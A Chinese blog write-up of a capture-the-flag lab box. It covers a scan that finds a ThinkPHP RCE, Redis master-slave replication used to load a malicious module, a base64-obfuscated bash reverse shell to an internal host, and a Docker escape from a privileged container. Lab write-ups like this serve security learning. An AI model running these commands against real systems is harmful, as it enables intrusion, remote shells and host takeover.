---
title: 群友靶机-exchange
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/07/13/exchange
published_at: '2025-07-13'
archived_at: '2027-01-01'
category: 80-dev-ops
tags:
- thinkphp
- redis
- docker
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:a06bd5394120026b7b79796e6a16193ea71b0e06c1522695a4a669e26a82e9de
---

> **原文标题**：群友靶机-exchange
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/07/13/exchange>
> **发布日期**：2025-07-13 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

hmv

## thinkphp

端口扫描

```cmd
fscan -h 192.168.56.113

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
192.168.56.113:22 open
192.168.56.113:80 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://192.168.56.113     code:302 len:0      title:None 跳转url: http://192.168.56.113/index/login/login/token/310a2d5b87013d8ae7c0fa3faf59674d.html
[*] WebTitle http://192.168.56.113/index/login/login/token/310a2d5b87013d8ae7c0fa3faf59674d.html code:200 len:7757   title:MazeSec靶机测试
[+] PocScan http://192.168.56.113 poc-yaml-thinkphp5023-method-rce poc1
```

发现存在thinkphp的洞，直接梭哈了。

![](./images/01.webp)

但是没有flag，并且发现有双网卡以及是docker环境。

![](./images/02.webp)

## redis

扫一下这两个

![](./images/03.webp)

![](./images/04.webp)

172.19.0.2有一个redis。这里直接用工具梭哈失败了，并且没有web环境，也没有ssh端口，所有只有两个思路了，定时计划和主从复制。

我这里是打的主从复制。

redis执行：

```bash
redis> config set dir /tmp
OK
redis> config set dbfilename exp.so
OK
redis> slaveof 172.19.0.3 15000
OK
```

主机收到请求

![](./images/05.webp)

然后加载恶意so文件

```bash
redis> module load /tmp/exp.so
OK
redis> MODULE LIST
1) 1) name
   2) RedisRuntime
   3) ver
   4) 1
```

现在就有shell了。这一步我是把我主机的端口映射到了靶机上面，靶机上运行Awsome-Redis-Rogue-Server应该也行，但是好像缺了库来着我就没试。

![](./images/06.webp)

## root

弹一个shell出来

```bash
redis> RedisRuntime.exec "echo YmFzaCAtaSA+JiAgIC9kZXYvdGNwLzE3Mi4xOS4wLjMvMjM0NSAwPiYx|base64 -d|bash -i"
```

然后看了群里的提示说root密码就是root密码，回去翻thinkphp的数据库

![](./images/07.webp)

都试了一下发现是whatcanisay

![](./images/08.webp)

最后是一个docker逃逸

```bash
cat /proc/self/status | grep CapEff
CapEff: 0000003fffffffff
cat /proc/partitions
major minor  #blocks  name

   8        0   31457280 sda
   8        1   30455808 sda1
   8        2          1 sda2
   8        5     998400 sda5
  11        0    1048575 sr0
```

发现是一个特权模式启动的docker，那直接挂载一下宿主机的目录就可以了

![](./images/09.webp)

读root的flag

![](./images/10.webp)
